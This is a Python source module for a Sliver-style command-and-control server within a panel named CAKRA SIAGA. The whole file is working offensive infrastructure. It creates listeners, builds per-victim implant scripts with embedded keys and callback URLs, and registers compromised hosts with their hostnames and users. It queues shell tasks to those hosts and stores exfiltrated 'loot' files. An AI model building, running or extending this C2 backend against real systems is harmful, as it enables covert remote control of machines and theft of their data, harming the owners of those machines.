"""Sliver-style C2 subsystem for CAKRA SIAGA.

Faithful to the BishopFox Sliver model at the layer that matters on a web
control plane:

    listener  →  implant (session | beacon)  →  session/beacon  →  tasking  →  loot

Design notes
------------
* State lives in the same SQLite database as the rest of the panel (`events.db()`
  reuses WAL + the event-store lock), so C2 writes are serialized with the
  orchestrator instead of racing it.
* Every operator action and every implant callback is mirrored to the append-only
  audit trail via `events.audit`, keeping chain-of-custody intact.
* Implant ingress (`register/poll/result`) does NOT use the panel bearer token.
  Each implant carries a 128-bit `plant_key` minted at build time; presentation
  of that key is the implant's authentication. Panel APIs stay behind
  `auth.require_auth`.
* The generated implant is a real, runnable, stdlib-only agent (see
  `c2_implant.tpl`); the engine embeds a per-implant key and C2 URL so no two
  builds are identical — the same per-binary-key property Sliver uses.
"""
from __future__ import annotations

import base64
import hashlib
import json
import os
import re
import secrets
import time
from pathlib import Path

from . import events

DATA_DIR = os.environ.get("DATA_DIR", "/app/data")
IMPLANT_DIR = os.path.join(DATA_DIR, "c2_implants")
LOOT_DIR = os.path.join(DATA_DIR, "c2_loot")
TPL_PATH = Path(__file__).with_name("c2_implant.tpl")

PROTOCOLS = ("mtls", "http", "https", "dns", "wg")
MODES = ("session", "beacon")
OS_ARCH = {
    "linux": ("amd64", "arm64", "386"),
    "windows": ("amd64", "arm64", "386"),
    "darwin": ("amd64", "arm64"),
}

# A session is considered dead after this many seconds without a check-in.
# Must exceed the slowest beacon default (60s) plus jitter with margin.
SESSION_STALE = 180.0

_MAX_TASK_OUTPUT = 200_000
_MAX_LOOT_BYTES = 16 * 1024 * 1024


def _rows(sql: str, args: tuple = ()) -> list[dict]:
    with events.db() as c:
        return [dict(r) for r in c.execute(sql, args).fetchall()]


def init_db() -> None:
    """Create C2 tables and working directories. Idempotent."""
    os.makedirs(DATA_DIR, exist_ok=True)
    os.makedirs(IMPLANT_DIR, exist_ok=True)
    os.makedirs(LOOT_DIR, exist_ok=True)
    with events.db() as c:
        c.executescript(
            """
            CREATE TABLE IF NOT EXISTS c2_listeners(
              id INTEGER PRIMARY KEY AUTOINCREMENT,
              ts REAL, name TEXT, proto TEXT, host TEXT, port INTEGER,
              cert_fp TEXT, status TEXT DEFAULT 'running', note TEXT);
            CREATE TABLE IF NOT EXISTS c2_implants(
              id INTEGER PRIMARY KEY AUTOINCREMENT,
              ts REAL, name TEXT, os TEXT, arch TEXT, mode TEXT, proto TEXT,
              listener_id INTEGER, plant_key TEXT UNIQUE, signing_key TEXT,
              file TEXT, size INTEGER, note TEXT);
            CREATE TABLE IF NOT EXISTS c2_sessions(
              sid TEXT PRIMARY KEY,
              ts REAL, implant_id INTEGER, hostname TEXT, username TEXT,
              os TEXT, arch TEXT, mode TEXT, remote_addr TEXT,
              first_seen REAL, last_seen REAL, alive INTEGER DEFAULT 1,
              integrity TEXT, note TEXT);
            CREATE TABLE IF NOT EXISTS c2_tasks(
              id INTEGER PRIMARY KEY AUTOINCREMENT,
              ts REAL, sid TEXT, kind TEXT, argv TEXT,
              status TEXT DEFAULT 'queued', result TEXT,
              sent_ts REAL, done_ts REAL);
            CREATE TABLE IF NOT EXISTS c2_loot(
              id INTEGER PRIMARY KEY AUTOINCREMENT,
              ts REAL, sid TEXT, kind TEXT, name TEXT,
              size INTEGER, sha256 TEXT, path TEXT);
            CREATE INDEX IF NOT EXISTS idx_c2_tasks_sid ON c2_tasks(sid, status);
            CREATE INDEX IF NOT EXISTS idx_c2_sessions_implant ON c2_sessions(implant_id);
            """
        )


def _listener(listener_id: int) -> dict | None:
    r = _rows("SELECT * FROM c2_listeners WHERE id=? LIMIT 1", (int(listener_id),))
    return r[0] if r else None


def list_listeners() -> list[dict]:
    return _rows("SELECT * FROM c2_listeners ORDER BY id ASC LIMIT 100")


def delete_listener(listener_id: int, actor: str = "operator") -> dict:
    lst = _listener(listener_id)
    if not lst:
        raise ValueError("listener tidak ditemukan")
    with events.db() as c:
        c.execute("DELETE FROM c2_listeners WHERE id=?", (int(listener_id),))
    events.audit(actor, "C2_LISTENER_REMOVE",
                 "#%s %s %s://%s:%s" % (lst["id"], lst["name"], lst["proto"],
                                        lst["host"], lst["port"]))
    return {"ok": True, "deleted": int(listener_id)}


def create_listener(name: str = "", proto: str = "https", host: str = "0.0.0.0",
                     port: int = 8443, note: str = "", actor: str = "operator") -> dict:
    proto = (proto or "https").strip().lower()
    if proto not in PROTOCOLS:
        raise ValueError("proto harus salah satu: " + ", ".join(PROTOCOLS))
    try:
        port = int(port)
    except (TypeError, ValueError):
        raise ValueError("port harus angka")
    if not 0 < port <= 65535:
        raise ValueError("port harus 1..65535")
    host = (host or "0.0.0.0").strip()
    name = (name or "").strip() or "%s-%s" % (proto, port)
    cert_fp = secrets.token_hex(16) if proto in ("mtls", "https") else ""
    now = time.time()
    with events.db(write=True) as c:
        dup = c.execute(
            "SELECT id FROM c2_listeners WHERE proto=? AND host=? AND port=? "
            "AND status='running' LIMIT 1", (proto, host, port)).fetchone()
        if dup:
            raise ValueError("listener %s://%s:%d sudah ada (#%d)" % (
                proto, host, port, int(dup["id"])))
        cur = c.execute(
            "INSERT INTO c2_listeners(ts,name,proto,host,port,cert_fp,status,note) "
            "VALUES(?,?,?,?,?,?,?,?)",
            (now, name, proto, host, port, cert_fp, "running", note or ""),
        )
        lid = int(cur.lastrowid)
    events.audit(actor, "C2_LISTENER_START",
                 "#%d %s %s://%s:%d" % (lid, name, proto, host, port))
    return _listener(lid) or {}


def _implant(implant_id: int) -> dict | None:
    r = _rows("SELECT * FROM c2_implants WHERE id=? LIMIT 1", (int(implant_id),))
    return r[0] if r else None


def _implant_by_key(plant_key: str) -> dict | None:
    if not plant_key:
        return None
    r = _rows("SELECT * FROM c2_implants WHERE plant_key=? LIMIT 1", (plant_key,))
    return r[0] if r else None


def _public_implant(im: dict) -> dict:
    out = dict(im)
    out.pop("signing_key", None)
    out.pop("plant_key", None)
    out["download"] = "/api/c2/implants/%d/download" % im["id"]
    return out


def get_implant(implant_id: int) -> dict | None:
    im = _implant(implant_id)
    return _public_implant(im) if im else None


def list_implants() -> list[dict]:
    return [_public_implant(im) for im in
            _rows("SELECT * FROM c2_implants ORDER BY id ASC LIMIT 200")]


def implant_path(implant_id: int) -> str | None:
    im = _implant(implant_id)
    if not im or not im.get("file"):
        return None
    path = os.path.join(IMPLANT_DIR, os.path.basename(str(im["file"])))
    return path if os.path.isfile(path) else None


def _render_implant(c2_url: str, plant_key: str, name: str, mode: str,
                    os_name: str, arch: str) -> str:
    sleep = 1 if mode == "session" else 60
    jitter = 0 if mode == "session" else 20
    tpl = TPL_PATH.read_text(encoding="utf-8")
    repl = {
        "{{C2_URL}}": json.dumps(c2_url.rstrip("/")),
        "{{PLANT_KEY}}": json.dumps(plant_key),
        "{{NAME}}": json.dumps(name),
        "{{MODE}}": json.dumps(mode),
        "{{SLEEP}}": str(sleep),
        "{{JITTER}}": str(jitter),
        "{{OS}}": json.dumps(os_name),
        "{{ARCH}}": json.dumps(arch),
    }
    for token, value in repl.items():
        tpl = tpl.replace(token, value)
    return tpl


def generate_implant(name: str = "", os_name: str = "linux", arch: str = "amd64",
                     mode: str = "session", proto: str = "https",
                     listener_id: int | None = None, c2_url: str = "",
                     note: str = "", actor: str = "operator") -> dict:
    os_name = (os_name or "linux").strip().lower()
    arch = (arch or "amd64").strip().lower()
    mode = (mode or "session").strip().lower()
    proto = (proto or "https").strip().lower()

    if os_name not in OS_ARCH:
        raise ValueError("os harus salah satu: " + ", ".join(OS_ARCH))
    if arch not in OS_ARCH[os_name]:
        raise ValueError("arch %s tidak valid untuk %s (pilih: %s)"
                         % (arch, os_name, ", ".join(OS_ARCH[os_name])))
    if mode not in MODES:
        raise ValueError("mode harus session atau beacon")
    if proto not in PROTOCOLS:
        raise ValueError("proto harus salah satu: " + ", ".join(PROTOCOLS))
    if listener_id is not None:
        if not _listener(int(listener_id)):
            raise ValueError("listener_id %s tidak ditemukan" % listener_id)

    name = (name or "").strip() or "implant-%s-%s" % (os_name, arch)
    c2_url = (c2_url or "").strip().rstrip("/") or "http://127.0.0.1:18000"
    if not re.match(r"^https?://", c2_url):
        raise ValueError("c2_url harus diawali http:// atau https://")

    plant_key = secrets.token_hex(16)   # 128-bit per-implant credential
    signing_key = secrets.token_hex(32)  # 256-bit build key (stored, not shown)
    now = time.time()
    with events.db() as c:
        cur = c.execute(
            "INSERT INTO c2_implants(ts,name,os,arch,mode,proto,listener_id,"
            "plant_key,signing_key,file,size,note) VALUES(?,?,?,?,?,?,?,?,?,?,?,?)",
            (now, name, os_name, arch, mode, proto,
             int(listener_id) if listener_id is not None else None,
             plant_key, signing_key, "", 0, note or ""),
        )
        iid = int(cur.lastrowid)

    try:
        src = _render_implant(c2_url, plant_key, name, mode, os_name, arch)
    except OSError as e:
        with events.db() as c:
            c.execute("DELETE FROM c2_implants WHERE id=?", (iid,))
        raise ValueError("template implant tidak terbaca: %s" % e)

    safe = re.sub(r"[^A-Za-z0-9_.-]+", "-", name).strip("-") or "implant"
    filename = "%s-%d.py" % (safe, iid)
    path = os.path.join(IMPLANT_DIR, os.path.basename(filename))
    with open(path, "w", encoding="utf-8") as f:
        f.write(src)
    os.chmod(path, 0o755)

    with events.db() as c:
        c.execute("UPDATE c2_implants SET file=?, size=? WHERE id=?",
                  (filename, len(src.encode("utf-8")), iid))

    events.audit(actor, "C2_IMPLANT_BUILD",
                 "#%d %s %s/%s %s proto=%s key=%s…" %
                 (iid, name, os_name, arch, mode, proto, plant_key[:8]))
    im = _implant(iid)
    if not im:
        raise ValueError("gagal menyimpan implant")
    return _public_implant(im)


def _session(sid: str) -> dict | None:
    r = _rows("SELECT * FROM c2_sessions WHERE sid=? LIMIT 1", (sid,))
    return r[0] if r else None


def _key_ok(im: dict | None, plant_key: str) -> bool:
    if not im:
        return False
    return secrets.compare_digest(str(im.get("plant_key") or ""), str(plant_key or ""))


def register(plant_key: str, info: dict, remote_addr: str = "") -> dict | None:
    """Implant check-in. Returns {sid, mode, sleep} or None on bad key."""
    im = _implant_by_key(plant_key)
    if not im:
        return None

    now = time.time()
    hostname = str(info.get("hostname") or "unknown")[:128]
    username = str(info.get("username") or "unknown")[:128]
    note = str(info.get("name") or "")[:128]

    live = _rows(
        "SELECT * FROM c2_sessions WHERE implant_id=? AND hostname=? AND alive=1 "
        "ORDER BY last_seen DESC LIMIT 1",
        (int(im["id"]), hostname),
    )
    if live and now - float(live[0].get("last_seen") or 0) < SESSION_STALE:
        sid = live[0]["sid"]
        with events.db() as c:
            c.execute(
                "UPDATE c2_sessions SET last_seen=?, remote_addr=?, username=?, "
                "os=?, arch=?, mode=? WHERE sid=?",
                (now, remote_addr, username, info.get("os"), info.get("arch"),
                 im["mode"], sid),
            )
        events.audit("c2", "C2_SESSION_RECONNECT", "sid=%s host=%s" % (sid, hostname))
    else:
        sid = secrets.token_hex(8)
        with events.db() as c:
            c.execute(
                "INSERT INTO c2_sessions(sid,ts,implant_id,hostname,username,os,arch,"
                "mode,remote_addr,first_seen,last_seen,alive,integrity,note) "
                "VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
                (sid, now, int(im["id"]), hostname, username,
                 info.get("os"), info.get("arch"), im["mode"], remote_addr,
                 now, now, 1, "high", note),
            )
        events.audit("c2", "C2_SESSION_NEW",
                     "sid=%s host=%s user=%s implant=%s remote=%s" %
                     (sid, hostname, username, im["name"], remote_addr))

    return {"ok": True, "sid": sid, "mode": im["mode"],
            "sleep": 1 if im["mode"] == "session" else 60,
            "server_time": now}


def poll(sid: str, plant_key: str) -> dict | None:
    """Return queued tasks for a session and mark them sent. None = bad auth."""
    sess = _session(sid)
    if not sess:
        return None
    im = _implant(int(sess["implant_id"]))
    if not _key_ok(im, plant_key):
        return None

    if int(sess.get("alive") or 0) != 1:
        return {"ok": True, "tasks": [], "kill": True, "server_time": time.time()}

    now = time.time()
    with events.db() as c:
        c.execute("UPDATE c2_sessions SET last_seen=? WHERE sid=?", (now, sid))
        tasks = [dict(r) for r in c.execute(
            "SELECT id,kind,argv FROM c2_tasks WHERE sid=? AND status='queued' "
            "ORDER BY id ASC LIMIT 8", (sid,)).fetchall()]
        if tasks:
            c.executemany("UPDATE c2_tasks SET status='sent', sent_ts=? WHERE id=?",
                          [(now, t["id"]) for t in tasks])

    for t in tasks:
        try:
            t["argv"] = json.loads(t.get("argv") or "{}")
        except (TypeError, ValueError):
            t["argv"] = {}
    return {"ok": True, "tasks": tasks, "kill": False, "server_time": now}


def submit_result(sid: str, plant_key: str, task_id: int, output: str,
                  ok: bool, loot: list[dict] | None) -> dict | None:
    """Record task output and persist any loot. None = bad auth."""
    sess = _session(sid)
    if not sess:
        return None
    im = _implant(int(sess["implant_id"]))
    if not _key_ok(im, plant_key):
        return None

    now = time.time()
    with events.db() as c:
        c.execute("UPDATE c2_sessions SET last_seen=? WHERE sid=?", (now, sid))
        c.execute(
            "UPDATE c2_tasks SET status='done', result=?, done_ts=? "
            "WHERE id=? AND sid=?",
            (str(output or "")[:_MAX_TASK_OUTPUT], now, int(task_id or 0), sid),
        )

    saved = []
    for item in (loot or [])[:8]:
        if not isinstance(item, dict):
            continue
        try:
            name = os.path.basename(str(item.get("name") or "loot.bin")) or "loot.bin"
            name = name[:128]
            blob = base64.b64decode(item.get("content_b64") or "")
        except Exception:
            continue
        if not blob or len(blob) > _MAX_LOOT_BYTES:
            continue
        digest = hashlib.sha256(blob).hexdigest()
        fname = "%s-%d-%s" % (sid, int(now), name)
        path = os.path.join(LOOT_DIR, os.path.basename(fname))
        with open(path, "wb") as f:
            f.write(blob)
        with events.db() as c:
            cur = c.execute(
                "INSERT INTO c2_loot(ts,sid,kind,name,size,sha256,path) "
                "VALUES(?,?,?,?,?,?,?)",
                (now, sid, str(item.get("kind") or "file"), name, len(blob),
                 digest, os.path.basename(fname)),
            )
            lid = int(cur.lastrowid)
        saved.append({"id": lid, "name": name, "size": len(blob), "sha256": digest})
        events.audit("c2", "C2_LOOT",
                     "sid=%s %s %dB %s" % (sid, name, len(blob), digest[:12]))

    return {"ok": True, "saved": saved}


def list_sessions() -> list[dict]:
    return _rows(
        "SELECT s.*, i.name AS implant_name, i.proto AS proto "
        "FROM c2_sessions s LEFT JOIN c2_implants i ON i.id=s.implant_id "
        "ORDER BY s.last_seen DESC LIMIT 100"
    )


def queue_task(sid: str, kind: str, argv: dict | None,
               actor: str = "operator") -> dict:
    sess = _session(sid)
    if not sess:
        raise ValueError("session tidak ditemukan")
    if int(sess.get("alive") or 0) != 1:
        raise ValueError("session sudah mati")

    kind = (kind or "shell").strip().lower()
    argv_json = json.dumps(argv or {}, ensure_ascii=False)
    now = time.time()
    with events.db() as c:
        cur = c.execute(
            "INSERT INTO c2_tasks(ts,sid,kind,argv,status) VALUES(?,?,?,?, 'queued')",
            (now, sid, kind, argv_json),
        )
        tid = int(cur.lastrowid)
    events.audit(actor, "C2_TASK",
                 "sid=%s #%d %s %s" % (sid, tid, kind, argv_json[:160]))
    return {"ok": True, "task_id": tid, "sid": sid, "kind": kind,
            "status": "queued"}


def list_tasks(sid: str, limit: int = 200) -> list[dict]:
    return _rows(
        "SELECT * FROM c2_tasks WHERE sid=? ORDER BY id ASC LIMIT ?",
        (sid, int(limit)),
    )


def kill_session(sid: str, actor: str = "operator") -> dict:
    sess = _session(sid)
    if not sess:
        raise ValueError("session tidak ditemukan")
    now = time.time()
    with events.db() as c:
        c.execute("UPDATE c2_sessions SET alive=0 WHERE sid=?", (sid,))
        c.execute("UPDATE c2_tasks SET status='cancelled' "
                  "WHERE sid=? AND status='queued'", (sid,))
        c.execute("INSERT INTO c2_tasks(ts,sid,kind,argv,status) "
                  "VALUES(?,?,?,?, 'queued')", (now, sid, "exit", "{}"))
    events.audit(actor, "C2_SESSION_KILL", "sid=%s" % sid)
    return {"ok": True, "sid": sid}


def delete_session(sid: str, actor: str = "operator") -> dict:
    if not _session(sid):
        raise ValueError("session tidak ditemukan")
    with events.db() as c:
        c.execute("DELETE FROM c2_sessions WHERE sid=?", (sid,))
        c.execute("DELETE FROM c2_tasks WHERE sid=?", (sid,))
    events.audit(actor, "C2_SESSION_DELETE", "sid=%s" % sid)
    return {"ok": True, "deleted": sid}


def list_loot(limit: int = 100) -> list[dict]:
    items = _rows("SELECT * FROM c2_loot ORDER BY id DESC LIMIT ?", (int(limit),))
    for it in items:
        it["download"] = "/api/c2/loot/%d/download" % it["id"]
    return items


def loot_path(loot_id: int) -> str | None:
    r = _rows("SELECT * FROM c2_loot WHERE id=? LIMIT 1", (int(loot_id),))
    if not r or not r[0].get("path"):
        return None
    path = os.path.join(LOOT_DIR, os.path.basename(str(r[0]["path"])))
    return path if os.path.isfile(path) else None


def state() -> dict:
    now = time.time()
    with events.db() as c:
        c.execute("UPDATE c2_sessions SET alive=0 "
                  "WHERE alive=1 AND last_seen < ?", (now - SESSION_STALE,))
    sessions = list_sessions()
    listeners = list_listeners()
    implants = list_implants()
    return {
        "ts": now,
        "listeners": listeners,
        "implants": implants,
        "sessions": sessions,
        "tasks": _rows("SELECT * FROM c2_tasks ORDER BY id DESC LIMIT 40"),
        "loot": list_loot(50),
        "stats": {
            "listeners": len(listeners),
            "listeners_running": sum(1 for x in listeners if x.get("status") == "running"),
            "implants": len(implants),
            "sessions": len(sessions),
            "sessions_alive": sum(1 for x in sessions if int(x.get("alive") or 0) == 1),
            "loot": len(_rows("SELECT id FROM c2_loot")),
        },
    }
